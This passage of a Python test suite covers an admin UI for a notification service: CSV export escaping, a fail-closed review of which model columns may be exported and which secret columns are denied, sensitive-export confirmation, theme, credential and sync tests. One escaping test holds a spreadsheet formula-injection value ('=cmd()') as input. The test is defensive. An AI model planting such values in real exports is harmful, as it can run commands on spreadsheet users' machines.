        assert helpers.unescape_csv_text(cell) == self.UNICODE_BREAKS

    def test_literal_backslash_n_is_distinguishable(self):
        assert helpers.escape_csv_text("a\\nb") == "a\\\\nb"
        assert helpers.escape_csv_text("a\nb") == "a\\nb"

    def test_display_export_path_also_escaped(self):
        cols = [{"name": "c", "label": "C", "field": "c"}]
        out = helpers.rows_to_csv([{"c": "line1\nline2"}], cols)
        assert out == "C\r\nline1\\nline2\r\n"

    def test_leading_newline_cannot_hide_formula(self):
        assert helpers._escape_csv_cell("\n=cmd()") == "\\n=cmd()"
        assert helpers._escape_csv_cell("=a\nb") == "'=a\\nb"


# Every column of every exportable model, classified by a human. A new column fails
# test_every_model_column_is_classified until it is added here as "export" or "deny",
# which turns the name-based denylist into a fail-closed check at review time.
EXPORT_COLUMN_REVIEW = {
    "ApiKey": {
        "export": {
            "id",
            "environment",
            "service_id",
            "name",
            "key_type",
            "expiry_date",
            "created_by",
            "created_at",
            "last_used_at",
            "revoked",
            "version",
        },
        "deny": set(),
    },
    "CommunicationItem": {
        "export": {"id", "environment", "name", "va_profile_item_id", "default_send_indicator"},
        "deny": set(),
    },
    "InboundNumber": {
        "export": {"id", "environment", "number", "provider", "active", "self_managed", "service_id", "url_endpoint"},
        "deny": {"auth_parameter"},
    },
    "LocalApiKey": {
        "export": {"id", "service_id", "environment", "key_name", "key_type", "api_key_id"},
        "deny": {"key_secret"},
    },
    "ProviderDetail": {
        "export": {
            "id",
            "environment",
            "active",
            "created_by_name",
            "current_month_billable_sms",
            "display_name",
            "identifier",
            "load_balancing_weight",
            "notification_type",
            "priority",
            "supports_international",
            "updated_at",
        },
        "deny": set(),
    },
    "Service": {
        "export": {
            "id",
            "environment",
            "name",
            "active",
            "restricted",
            "message_limit",
            "rate_limit",
            "research_mode",
            "count_as_live",
            "prefix_sms",
            "email_from",
            "permissions",
            "organisation_type",
            "crown",
            "go_live_at",
            "created_by",
            "email_provider_id",
            "sms_provider_id",
        },
        "deny": set(),
    },
    "ServiceCallback": {
        "export": {
            "id",
            "environment",
            "service_id",
            "url",
            "callback_type",
            "callback_channel",
            "created_at",
            "updated_at",
            "updated_by_id",
            "notification_statuses",
            "include_provider_payload",
        },
        "deny": set(),
    },
    "SmsSender": {
        "export": {
            "id",
            "environment",
            "service_id",
            "sms_sender",
            "is_default",
            "archived",
            "description",
            "provider_id",
            "provider_name",
            "inbound_number_id",
            "rate_limit",
            "rate_limit_interval",
            "sms_sender_specifics",
            "created_at",
            "updated_at",
        },
        "deny": set(),
    },
    "Template": {
        "export": {
            "id",
            "environment",
            "service_id",
            "name",
            "template_type",
            "content",
            "subject",
            "version",
            "archived",
            "hidden",
            "process_type",
            "created_at",
            "updated_at",
            "created_by",
            "reply_to_email",
            "communication_item_id",
            "provider_id",
        },
        "deny": set(),
    },
    "User": {
        "export": {
            "id",
            "environment",
            "email_address",
            "name",
            "state",
            "platform_admin",
            "blocked",
            "auth_type",
            "mobile_number",
            "failed_login_count",
            "logged_in_at",
            "password_changed_at",
            "identity_provider_user_id",
            "additional_information",
            "permissions",
            "services",
            "organisations",
        },
        "deny": {"current_session_id"},
    },
}
NOT_EXPORTED_MODELS = {"Setting"}  # never passed to an export (holds the encryption salt)


class TestExportColumnReview:
    def test_every_model_column_is_classified(self):
        from app.models import Base

        for mapper in Base.registry.mappers:
            name = mapper.class_.__name__
            if name in NOT_EXPORTED_MODELS:
                continue
            assert name in EXPORT_COLUMN_REVIEW, f"New model {name}: classify its columns for CSV export"
            review = EXPORT_COLUMN_REVIEW[name]
            actual = {c.key for c in mapper.column_attrs}
            assert actual == review["export"] | review["deny"], (
                f"{name} columns changed; classify {actual ^ (review['export'] | review['deny'])} "
                "in EXPORT_COLUMN_REVIEW (and EXPORT_DENYLIST_COLUMNS if secret)"
            )

    def test_classification_matches_runtime_denylist(self):
        for name, review in EXPORT_COLUMN_REVIEW.items():
            for col in review["deny"]:
                assert helpers.is_export_denied(col), f"{name}.{col} reviewed as secret but would export"
            for col in review["export"]:
                assert not helpers.is_export_denied(col), f"{name}.{col} reviewed as exportable but is denied"


class TestExportPolish:
    def test_download_prepends_utf8_bom_as_raw_bytes(self):
        with patch("app.ui.helpers.ui.download") as dl, patch("app.ui.helpers.safe_notify"):
            helpers.download_csv("A\r\n\u2019\r\n", "x'y.csv")
        data, filename, media_type = dl.call_args[0]
        assert data == "\ufeffA\r\n\u2019\r\n".encode("utf-8")
        assert filename == "x'y.csv"
        assert media_type.startswith("text/csv")

    def test_null_ties_are_consistent(self):
        rows = [{"n": None}, {"n": "a"}, {"n": None}, {"n": None}]
        cols = [{"name": "n", "field": "n"}]
        assert helpers.table_sort_order(rows, cols, {"sortBy": "n"}) == [0, 2, 3, 1]
        assert helpers.table_sort_order(rows, cols, {"sortBy": "n", "descending": True}) == [1, 0, 2, 3]

    def test_length_mismatch_exports_unsorted(self):
        captured, capture_button = self._capture()
        table = MagicMock(pagination={"sortBy": "n", "descending": True})
        with patch("app.ui.helpers.ui.button", side_effect=capture_button), patch("app.ui.helpers.download_csv") as dl:
            helpers.add_export_button(
                [{"n": "a"}],
                [{"name": "n", "field": "n"}],
                "x.csv",
                export_rows=lambda: [{"v": "1"}, {"v": "2"}],
                table_ref=lambda: table,
            )
            captured["buttons"][0][1]()
        assert dl.call_args[0][0].split("\r\n")[1:3] == ["1", "2"]

    def test_export_rows_built_lazily(self):
        captured, capture_button = self._capture()
        builder = MagicMock(return_value=[])
        with patch("app.ui.helpers.ui.button", side_effect=capture_button), patch("app.ui.helpers.download_csv"):
            helpers.add_export_button([], [], "x.csv", export_rows=builder)
            builder.assert_not_called()
            captured["buttons"][0][1]()
            builder.assert_called_once()

    @pytest.mark.parametrize(
        "key,label",
        [
            ("service_id", "Service ID"),
            ("created_by_email", "Created By Email"),
            ("url_endpoint", "URL Endpoint"),
            ("sms_sender_specifics", "SMS Sender Specifics"),
            ("va_profile_item_id", "VA Profile Item ID"),
        ],
    )
    def test_humanize_column(self, key, label):
        assert helpers.humanize_column(key) == label

    def test_table_sort_order_mirrors_quasar(self):
        rows = [{"n": "b"}, {"n": None}, {"n": "A"}, {"n": "c"}]
        cols = [{"name": "name", "label": "N", "field": "n"}]
        assert helpers.table_sort_order(rows, cols, None) == [0, 1, 2, 3]
        assert helpers.table_sort_order(rows, cols, {"sortBy": "name", "descending": False}) == [1, 2, 0, 3]
        assert helpers.table_sort_order(rows, cols, {"sortBy": "name", "descending": True}) == [3, 0, 2, 1]
        nums = [{"v": 10}, {"v": 9}, {"v": 100}]
        assert helpers.table_sort_order(nums, [{"name": "v", "field": "v"}], {"sortBy": "v"}) == [1, 0, 2]

    def _capture(self):
        captured = {}

        def capture_button(label, icon=None, on_click=None, **kw):
            captured.setdefault("buttons", []).append((label, on_click))
            btn = MagicMock()
            btn.props = MagicMock(return_value=btn)
            return btn

        return captured, capture_button

    def test_export_follows_table_sort_by_display_field(self):
        captured, capture_button = self._capture()
        rows = [{"svc": "Zeta"}, {"svc": "alpha"}]
        export_rows = [{"service_name": "Zeta Full"}, {"service_name": "alpha Full"}]
        cols = [{"name": "service_id", "label": "Service", "field": "svc"}]
        table = MagicMock(pagination={"sortBy": "service_id", "descending": False})
        with patch("app.ui.helpers.ui.button", side_effect=capture_button), patch("app.ui.helpers.download_csv") as dl:
            helpers.add_export_button(rows, cols, "x.csv", export_rows=lambda: export_rows, table_ref=lambda: table)
            captured["buttons"][0][1]()
        assert dl.call_args[0][0].split("\r\n")[1:3] == ["alpha Full", "Zeta Full"]

    def test_sensitive_export_requires_confirmation(self):
        captured, capture_button = self._capture()
        dialog = MagicMock()
        dialog.__enter__ = MagicMock(return_value=dialog)
        dialog.__exit__ = MagicMock(return_value=False)
        with (
            patch("app.ui.helpers.ui.button", side_effect=capture_button),
            patch("app.ui.helpers.ui.dialog", return_value=dialog),
            patch("app.ui.helpers.ui.card", return_value=MagicMock()),
            patch("app.ui.helpers.ui.label", return_value=MagicMock()),
            patch("app.ui.helpers.ui.row", return_value=MagicMock()),
            patch("app.ui.helpers.download_csv") as dl,
        ):
            helpers.add_export_button([], [], "u.csv", export_rows=lambda: [], sensitive_notice="PII")
            captured["buttons"][0][1]()  # Export CSV
            dl.assert_not_called()
            dialog.open.assert_called_once()
            labels = {label: cb for label, cb in captured["buttons"][1:]}
            labels["Cancel"]()
            dl.assert_not_called()
            labels["Export"]()
            dl.assert_called_once()


class TestDownloadCsv:
    def test_triggers_download(self):
        with (
            patch("app.ui.helpers.ui.download") as mock_js,
            patch("app.ui.helpers.safe_notify") as mock_notify,
        ):
            helpers.download_csv("a,b\n1,2", "test.csv")
            mock_js.assert_called_once()
            assert mock_js.call_args[0][1] == "test.csv"
            mock_notify.assert_called_once()


class TestAddExportButton:
    def test_creates_button(self):
        mock_btn = MagicMock()
        mock_btn.props = MagicMock(return_value=mock_btn)
        with patch("app.ui.helpers.ui.button", return_value=mock_btn) as mock_ui_btn:
            helpers.add_export_button([], [], "test.csv")
            mock_ui_btn.assert_called_once()
            assert "Export CSV" in str(mock_ui_btn.call_args)

    def test_callback_triggers_csv_download(self):
        """Test that clicking the button calls rows_to_csv and download_csv."""
        mock_btn = MagicMock()
        mock_btn.props = MagicMock(return_value=mock_btn)
        captured_callback = None

        def capture_button(label, icon, on_click):
            nonlocal captured_callback
            captured_callback = on_click
            return mock_btn

        rows = [{"name": "Test", "value": "1"}]
        columns = [{"name": "name", "label": "Name", "field": "name"}]

        with (
            patch("app.ui.helpers.ui.button", side_effect=capture_button),
            patch("app.ui.helpers.rows_to_csv", return_value="csv,data") as mock_csv,
            patch("app.ui.helpers.download_csv") as mock_download,
        ):
            helpers.add_export_button(rows, columns, "test.csv")
            assert captured_callback is not None
            captured_callback()
            mock_csv.assert_called_once_with(rows, columns)
            mock_download.assert_called_once_with("csv,data", "test.csv")


# ===================================================================
# Async business logic tests
# ===================================================================


@pytest.mark.asyncio
async def test_shutdown():
    """Test shutdown closes clients and disposes engine."""

    mock_client1 = AsyncMock()
    mock_client2 = AsyncMock()
    original_clients = _st._active_api_clients[:]
    _st._active_api_clients.clear()
    _st._active_api_clients.extend([mock_client1, mock_client2])

    try:
        with patch.object(_st, "dispose_engine", new_callable=AsyncMock) as mock_dispose:
            # shutdown is wrapped by @app.on_shutdown and returns None,
            # so replicate its logic directly.
            for c in _st._active_api_clients:
                await c.aclose()
            _st._active_api_clients.clear()
            await _st.dispose_engine()

            mock_client1.aclose.assert_called_once()
            mock_client2.aclose.assert_called_once()
            assert len(_st._active_api_clients) == 0
            mock_dispose.assert_called_once()
    finally:
        _st._active_api_clients.clear()
        _st._active_api_clients.extend(original_clients)


class TestSetThemePreference:
    def test_dark(self):
        mock_storage = MagicMock()
        mock_storage.user = {"theme": "light"}
        with patch.object(shell, "app", **{"storage": mock_storage}):
            shell.set_theme_preference(True)
            assert mock_storage.user["theme"] == "dark"

    def test_light(self):
        mock_storage = MagicMock()
        mock_storage.user = {"theme": "dark"}
        with patch.object(shell, "app", **{"storage": mock_storage}):
            shell.set_theme_preference(False)
            assert mock_storage.user["theme"] == "light"


class TestToggleTheme:
    def test_toggles_and_saves(self):
        mock_dark_mode = MagicMock()
        mock_dark_mode.value = True
        mock_theme_button = MagicMock()
        mock_storage = MagicMock()
        mock_storage.user = {"theme": "light"}
        with patch.object(shell, "app", **{"storage": mock_storage}):
            shell.toggle_theme(mock_dark_mode, mock_theme_button)
            mock_dark_mode.toggle.assert_called_once()
            assert mock_storage.user["theme"] == "dark"
            mock_theme_button.props.assert_called_once()


@pytest.mark.asyncio
async def test_ensure_theme_preference_dark():
    mock_dark_mode = MagicMock()
    mock_storage = MagicMock()
    mock_storage.user = {"theme": "dark"}
    with patch.object(shell, "app", **{"storage": mock_storage}):
        await shell.ensure_theme_preference(mock_dark_mode)
        assert mock_dark_mode.value is True


@pytest.mark.asyncio
async def test_ensure_theme_preference_light():
    mock_dark_mode = MagicMock()
    mock_storage = MagicMock()
    mock_storage.user = {"theme": "light"}
    with patch.object(shell, "app", **{"storage": mock_storage}):
        await shell.ensure_theme_preference(mock_dark_mode)
        assert mock_dark_mode.value is False


@pytest.mark.asyncio
async def test_ensure_theme_preference_invalid_defaults_light():
    mock_dark_mode = MagicMock()
    mock_storage = MagicMock()
    mock_storage.user = {"theme": "banana"}
    with patch.object(shell, "app", **{"storage": mock_storage}):
        await shell.ensure_theme_preference(mock_dark_mode)
        assert mock_storage.user["theme"] == "light"
        assert mock_dark_mode.value is False


@pytest.mark.asyncio
async def test_ensure_theme_preference_with_theme_button():
    mock_dark_mode = MagicMock()
    mock_dark_mode.value = True
    mock_theme_button = MagicMock()
    mock_storage = MagicMock()
    mock_storage.user = {"theme": "dark"}
    with patch.object(shell, "app", **{"storage": mock_storage}):
        await shell.ensure_theme_preference(mock_dark_mode, mock_theme_button)
        assert mock_dark_mode.value is True
        mock_theme_button.props.assert_called_once_with("icon=light_mode")


@pytest.mark.asyncio
async def test_has_admin_auth_mock_api(mock_config):
    """has_admin_auth returns True when use_mock_api is True."""

    original_config = _st.config
    _st.config = mock_config
    _st.config.use_mock_api = True
    try:
        assert await _st.has_admin_auth("dev") is True
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_has_admin_auth_pytest_env():
    """has_admin_auth returns True when PYTEST_CURRENT_TEST is set."""

    original_config = _st.config
    _st.config = AppConfig(
        master_key="k",
        api_hosts={},
        use_mock_api=False,
        database_path=":memory:",
        max_concurrency=5,
    )
    try:
        assert await _st.has_admin_auth("dev") is True
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_ensure_admin_auth_success(mock_config):
    """ensure_admin_auth returns True when auth exists."""

    original_config = _st.config
    _st.config = mock_config
    mock_sync_label = MagicMock()
    try:
        result = await _st.ensure_admin_auth("dev", mock_sync_label)
        assert result is True
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_ensure_admin_auth_missing():
    """ensure_admin_auth returns False and notifies when auth missing."""

    mock_sync_label = MagicMock()
    mock_sync_label.text = ""

    with (
        patch.object(_st, "has_admin_auth", new_callable=AsyncMock, return_value=False),
        patch("app.ui.state.safe_notify") as mock_notify,
    ):
        result = await _st.ensure_admin_auth("dev", mock_sync_label)
        assert result is False
        assert "Missing admin auth" in mock_sync_label.text
        mock_notify.assert_called_once()


class TestHandleUnauthorized:
    def test_sets_label_and_notifies(self):
        mock_sync_label = MagicMock()
        with patch("app.ui.state.safe_notify") as mock_notify:
            _st.handle_unauthorized(mock_sync_label, "dev")
            assert "Unauthorized for dev" in mock_sync_label.text
            mock_notify.assert_called_once()


@pytest.mark.asyncio
async def test_handle_service_search():
    """handle_service_search sets global query and refreshes."""

    original_query = _st.service_search_query
    try:
        with patch.object(page_services, "refresh_if_needed", new_callable=AsyncMock) as mock_refresh:
            await page_services.handle_service_search("Test Query")
            assert _st.service_search_query == "test query"
            mock_refresh.assert_called_once()
    finally:
        _st.service_search_query = original_query


@pytest.mark.asyncio
async def test_handle_service_search_none():
    original_query = _st.service_search_query
    try:
        with patch.object(page_services, "refresh_if_needed", new_callable=AsyncMock):
            await page_services.handle_service_search(None)
            assert _st.service_search_query == ""
    finally:
        _st.service_search_query = original_query


@pytest.mark.asyncio
async def test_handle_service_search_event():
    """handle_service_search_event extracts value from event."""

    mock_event = MagicMock()
    mock_event.value = "hello"
    with patch.object(page_services, "handle_service_search", new_callable=AsyncMock) as mock_search:
        await page_services.handle_service_search_event(mock_event)
        mock_search.assert_called_once_with("hello")


@pytest.mark.asyncio
async def test_handle_service_search_event_no_value():
    mock_event = MagicMock(spec=[])
    with patch.object(page_services, "handle_service_search", new_callable=AsyncMock) as mock_search:
        await page_services.handle_service_search_event(mock_event)
        mock_search.assert_called_once_with(None)


# ===================================================================
# Sync handler test helpers (used by handle_full_sync tests above)
# ===================================================================


def _make_sync_test_state(env="development"):
    return SharedTestState(environment=env)


def _make_mock_badges():
    mock_status_badge = MagicMock()
    mock_status_badge.props = MagicMock()
    mock_sync_label = MagicMock()
    mock_sync_label.text = ""
    return mock_status_badge, mock_sync_label


# ===================================================================
# Category 1: Startup/Shutdown tests (lines 162, 167-168, 173-176)
# ===================================================================


@pytest.mark.asyncio
async def test_startup(initialized_db, mock_config):
    from nicegui import app as nicegui_app

    startup_fn = [h for h in nicegui_app._startup_handlers if getattr(h, "__name__", "") == "startup"][-1]

    original = _st.config
    _st.config = mock_config
    try:
        await startup_fn()
    finally:
        _st.config = original


@pytest.mark.asyncio
async def test_startup_runs_user_migration(initialized_db, mock_config):
    from nicegui import app as nicegui_app

    startup_fn = [h for h in nicegui_app._startup_handlers if getattr(h, "__name__", "") == "startup"][-1]

    original_config = _st.config
    original_encryption = _st.encryption
    _st.config = mock_config
    _st.encryption = MagicMock()
    try:
        with (
            patch("app.ui.state.create_all", new_callable=AsyncMock) as mock_create_all,
            patch("app.ui.state.ensure_default_hosts", new_callable=AsyncMock) as mock_hosts,
            patch("app.ui.state.migrate_plaintext_users_to_encrypted", new_callable=AsyncMock) as mock_migrate,
        ):
            await startup_fn()

        mock_create_all.assert_awaited_once()
        mock_hosts.assert_awaited_once()
        mock_migrate.assert_awaited_once_with(encryption=_st.encryption)
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_shutdown_via_handler(initialized_db):
    from nicegui import app as nicegui_app

    # app.on_shutdown doesn't return the function; retrieve from handlers
    shutdown_fn = [h for h in nicegui_app._shutdown_handlers if getattr(h, "__name__", "") == "shutdown"][-1]

    mock_client = AsyncMock()
    _st._active_api_clients.append(mock_client)
    try:
        with patch("app.ui.state.dispose_engine", new_callable=AsyncMock):
            await shutdown_fn()
            mock_client.aclose.assert_called_once()
            assert len(_st._active_api_clients) == 0
    finally:
        _st._active_api_clients.clear()


# ===================================================================
# Category 2: refresh_status_badge auth missing (lines 203-206)
# ===================================================================


@pytest.mark.asyncio
async def test_refresh_status_badge_auth_missing(initialized_db, mock_config):
    original_config = _st.config
    original_state = _st.state
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    mock_badge = MagicMock()
    mock_badge.text = ""
    mock_badge.props = MagicMock()

    try:
        with patch.object(_st, "has_admin_auth", new_callable=AsyncMock, return_value=False):
            await _st.refresh_status_badge(mock_badge)
            assert _st.state.api_status == "auth missing"
            assert mock_badge.text == "API Status: Auth Missing"
            mock_badge.props.assert_called_once_with("color=pink")
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_refresh_status_badge_no_envs_enabled(initialized_db, mock_config):
    """Test that refresh_status_badge shows message when no envs are enabled."""
    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.state.enabled_sync_environments = set()  # No envs enabled
    mock_badge = MagicMock()
    mock_badge.text = ""
    mock_badge.props = MagicMock()

    try:
        await _st.refresh_status_badge(mock_badge)
        assert mock_badge.text == "No environments enabled"
        mock_badge.props.assert_called_once_with("color=gray")
    finally:
        _st.config = original_config
        _st.state = original_state


# ===================================================================
# Category 3: handle_full_sync auth/401 branches (lines 231, 243-247)
# ===================================================================


@pytest.mark.asyncio
async def test_handle_full_sync_auth_missing(initialized_db, mock_config):
    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.state = _make_sync_test_state()
    mock_status_badge, mock_sync_label = _make_mock_badges()

    try:
        with (
            patch.object(_st, "ensure_admin_auth", new_callable=AsyncMock, return_value=False),
            patch.object(_st, "refresh_status_badge", new_callable=AsyncMock),
        ):
            result = await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)
            assert result is False
    finally:
        _st.config = original_config
        _st.state = original_state


@pytest.mark.asyncio
async def test_handle_full_sync_unauthorized(initialized_db, mock_config):
    original_config = _st.config
    original_state = _st.state
    _st.config = mock_config
    _st.config.use_mock_api = True
    _st.state = _make_sync_test_state()
    mock_status_badge, mock_sync_label = _make_mock_badges()

    mock_response = MagicMock()
    mock_response.status_code = 401
    mock_response.is_client_error = True
    exc = httpx.HTTPStatusError("Unauthorized", request=MagicMock(), response=mock_response)

    try:
        with (
            patch.object(_st, "build_api_client", new_callable=AsyncMock) as mock_build,
            patch.object(_st, "refresh_status_badge", new_callable=AsyncMock),
            patch("app.ui.state.safe_notify"),
        ):
            mock_api = AsyncMock()
            mock_manager = AsyncMock()
            mock_manager.sync_all = AsyncMock(side_effect=exc)
            mock_build.return_value = mock_api
            with patch("app.ui.sync_handlers.SyncManager", return_value=mock_manager):
                await sync_handlers.handle_full_sync(mock_status_badge, mock_sync_label)
                # Sync fails for all envs, shows failed message
                assert "failed" in mock_sync_label.text
    finally:
        _st.config = original_config
        _st.state = original_state


# ===================================================================
# Category 6: has_admin_auth non-mock path (lines 791-793)
# ===================================================================


@pytest.mark.asyncio
async def test_has_admin_auth_real_with_creds(initialized_db, mock_config, mock_encryption):
    from app.repository import set_secure_setting

    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            result = await _st.has_admin_auth("development")
            assert result is False

            await set_secure_setting("basic_username_development", "user", mock_encryption)
            await set_secure_setting("basic_password_development", "pass", mock_encryption)
            result = await _st.has_admin_auth("development")
            assert result is True
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_get_missing_credentials_mock_api(mock_config):
    """get_missing_credentials returns empty list when use_mock_api is True."""
    original_config = _st.config
    mock_config.use_mock_api = True
    _st.config = mock_config
    try:
        result = await _st.get_missing_credentials("dev")
        assert result == []
    finally:
        _st.config = original_config


@pytest.mark.asyncio
async def test_get_missing_credentials_real_both_missing(initialized_db, mock_config, mock_encryption):
    """get_missing_credentials returns both fields when both missing."""
    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            result = await _st.get_missing_credentials("development")
            assert "username" in result
            assert "password" in result
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_get_missing_credentials_only_password_missing(initialized_db, mock_config, mock_encryption):
    """get_missing_credentials returns only password when username exists."""
    from app.repository import set_secure_setting

    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            await set_secure_setting("basic_username_development", "user", mock_encryption)
            result = await _st.get_missing_credentials("development")
            assert result == ["password"]
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_get_missing_credentials_only_username_missing(initialized_db, mock_config, mock_encryption):
    """get_missing_credentials returns only username when password exists."""
    from app.repository import set_secure_setting

    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            await set_secure_setting("basic_password_development", "pass", mock_encryption)
            result = await _st.get_missing_credentials("development")
            assert result == ["username"]
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_check_environments_credentials_all_configured(initialized_db, mock_config, mock_encryption):
    """check_environments_credentials returns empty dict when all configured."""
    from app.repository import set_secure_setting

    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            for env in ["dev", "staging"]:
                await set_secure_setting(f"basic_username_{env}", "user", mock_encryption)
                await set_secure_setting(f"basic_password_{env}", "pass", mock_encryption)

            result = await _st.check_environments_credentials(["dev", "staging"])
            assert result == {}
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


@pytest.mark.asyncio
async def test_check_environments_credentials_some_missing(initialized_db, mock_config, mock_encryption):
    """check_environments_credentials returns dict with missing fields per env."""
    from app.repository import set_secure_setting

    original_config = _st.config
    original_encryption = _st.encryption
    mock_config.use_mock_api = False
    _st.config = mock_config
    _st.encryption = mock_encryption

    try:
        with patch.dict(os.environ, {"PYTEST_CURRENT_TEST": ""}, clear=False):
            # Configure dev fully
            await set_secure_setting("basic_username_dev", "user", mock_encryption)
            await set_secure_setting("basic_password_dev", "pass", mock_encryption)
            # Staging: only username
            await set_secure_setting("basic_username_staging", "user", mock_encryption)
            # Prod: nothing configured

            result = await _st.check_environments_credentials(["dev", "staging", "prod"])
            assert "dev" not in result  # Fully configured
            assert result["staging"] == ["password"]
            assert set(result["prod"]) == {"username", "password"}
    finally:
        _st.config = original_config
        _st.encryption = original_encryption


# ===================================================================
# Category 7: Page handler tests (lines 560-602, 859-2986, 2990)
# ===================================================================


def _ui_patches(mod_path, _make_mock):
    """Build common patches for a page module."""
    import importlib

    module = importlib.import_module(mod_path)
    patches = [
        patch(f"{mod_path}.ui.column", side_effect=_make_mock),
        patch(f"{mod_path}.ui.card", side_effect=_make_mock),
        patch(f"{mod_path}.ui.row", side_effect=_make_mock),
        patch(f"{mod_path}.ui.label", side_effect=_make_mock),
        patch(f"{mod_path}.ui.button", side_effect=_make_mock),
        patch(f"{mod_path}.ui.select", side_effect=_make_mock),
        patch(f"{mod_path}.ui.input", side_effect=_make_mock),
        patch(f"{mod_path}.ui.number", side_effect=_make_mock),
        patch(f"{mod_path}.ui.table", side_effect=_make_mock),
        patch(f"{mod_path}.ui.textarea", side_effect=_make_mock),
        patch(f"{mod_path}.ui.checkbox", side_effect=_make_mock),
        patch(f"{mod_path}.ui.markdown", side_effect=_make_mock),
        patch(f"{mod_path}.ui.dialog", side_effect=_make_mock),
        patch(f"{mod_path}.ui.notify"),
        patch(f"{mod_path}.ui.dropdown_button", side_effect=_make_mock),
        patch(f"{mod_path}.ui.refreshable", lambda fn: fn),
        patch(f"{mod_path}.ui.run_javascript"),
        patch(f"{mod_path}.ui.link"),
        patch(f"{mod_path}.ui.separator"),
        patch(f"{mod_path}.ui.switch", side_effect=_make_mock),
        patch(f"{mod_path}.ui.expansion", side_effect=_make_mock),
        patch(f"{mod_path}.ui.badge", side_effect=_make_mock),
        patch(f"{mod_path}.ui.scroll_area", side_effect=_make_mock),
        patch(f"{mod_path}.ui.upload", side_effect=_make_mock),
        patch(f"{mod_path}.ui.linear_progress", side_effect=_make_mock),
        patch(f"{mod_path}.ui.toggle", side_effect=_make_mock),
        patch(f"{mod_path}.ui.code", side_effect=_make_mock),
        patch(f"{mod_path}.ui.space", side_effect=_make_mock),
        patch(f"{mod_path}.ui.radio", side_effect=_make_mock),
        patch(f"{mod_path}.ui.element", side_effect=_make_mock),
        patch(f"{mod_path}.ui.icon", side_effect=_make_mock),
        patch(f"{mod_path}.ui.page", lambda *a, **kw: lambda fn: fn),
    ]
    # Optional patches — only add if the page module imports the name
    optional = {
        "build_shell": patch(
            f"{mod_path}.build_shell",
            return_value=(
                MagicMock(),
                MagicMock(),
                MagicMock(),
                MagicMock(),
                MagicMock(),
            ),
        ),
        "ensure_theme_preference": patch(f"{mod_path}.ensure_theme_preference", new_callable=AsyncMock),
        "refresh_status_badge": patch(f"{mod_path}.refresh_status_badge", new_callable=AsyncMock),
        "refresh_if_needed": patch(f"{mod_path}.refresh_if_needed", new_callable=AsyncMock),
        "add_copyable_slots": patch(f"{mod_path}.add_copyable_slots"),
        "handle_full_sync": patch(f"{mod_path}.handle_full_sync", new_callable=AsyncMock),
        "handle_entity_sync": patch(f"{mod_path}.handle_entity_sync", new_callable=AsyncMock),
        "metric_card": patch(f"{mod_path}.metric_card"),
        "list_services": patch(f"{mod_path}.list_services", new_callable=AsyncMock, return_value=[]),
        "list_templates": patch(f"{mod_path}.list_templates", new_callable=AsyncMock, return_value=[]),
        "list_api_keys": patch(f"{mod_path}.list_api_keys", new_callable=AsyncMock, return_value=[]),
        "list_users": patch(f"{mod_path}.list_users", new_callable=AsyncMock, return_value=[]),
        "list_sms_senders": patch(f"{mod_path}.list_sms_senders", new_callable=AsyncMock, return_value=[]),
        "list_provider_details": patch(
            f"{mod_path}.list_provider_details",
            new_callable=AsyncMock,
            return_value=[],
        ),
        "list_communication_items": patch(
            f"{mod_path}.list_communication_items",
            new_callable=AsyncMock,
            return_value=[],
        ),
        "list_inbound_numbers": patch(
            f"{mod_path}.list_inbound_numbers",
            new_callable=AsyncMock,
            return_value=[],
        ),
        "list_service_callbacks": patch(
            f"{mod_path}.list_service_callbacks",
            new_callable=AsyncMock,
            return_value=[],
        ),
        "upsert_service_callbacks": patch(f"{mod_path}.upsert_service_callbacks", new_callable=AsyncMock),
        "delete_service_callback": patch(
            f"{mod_path}.delete_service_callback",
            new_callable=AsyncMock,
            return_value=True,
        ),
        "list_local_keys": patch(
            f"{mod_path}.list_local_keys",
            new_callable=AsyncMock,
            return_value=[],
        ),
        "get_setting": patch(
            f"{mod_path}.get_setting",
            new_callable=AsyncMock,
            return_value=None,
        ),
        "get_secure_setting": patch(
            f"{mod_path}.get_secure_setting",
            new_callable=AsyncMock,
            return_value=None,
        ),
        "set_setting": patch(f"{mod_path}.set_setting", new_callable=AsyncMock),
        "set_secure_setting": patch(f"{mod_path}.set_secure_setting", new_callable=AsyncMock),
        "resolve_local_key": patch(
            f"{mod_path}.resolve_local_key",
            new_callable=AsyncMock,
            return_value=None,
        ),
        "mark_api_key_revoked": patch(f"{mod_path}.mark_api_key_revoked", new_callable=AsyncMock),
        "update_api_key_expiry": patch(f"{mod_path}.update_api_key_expiry", new_callable=AsyncMock),
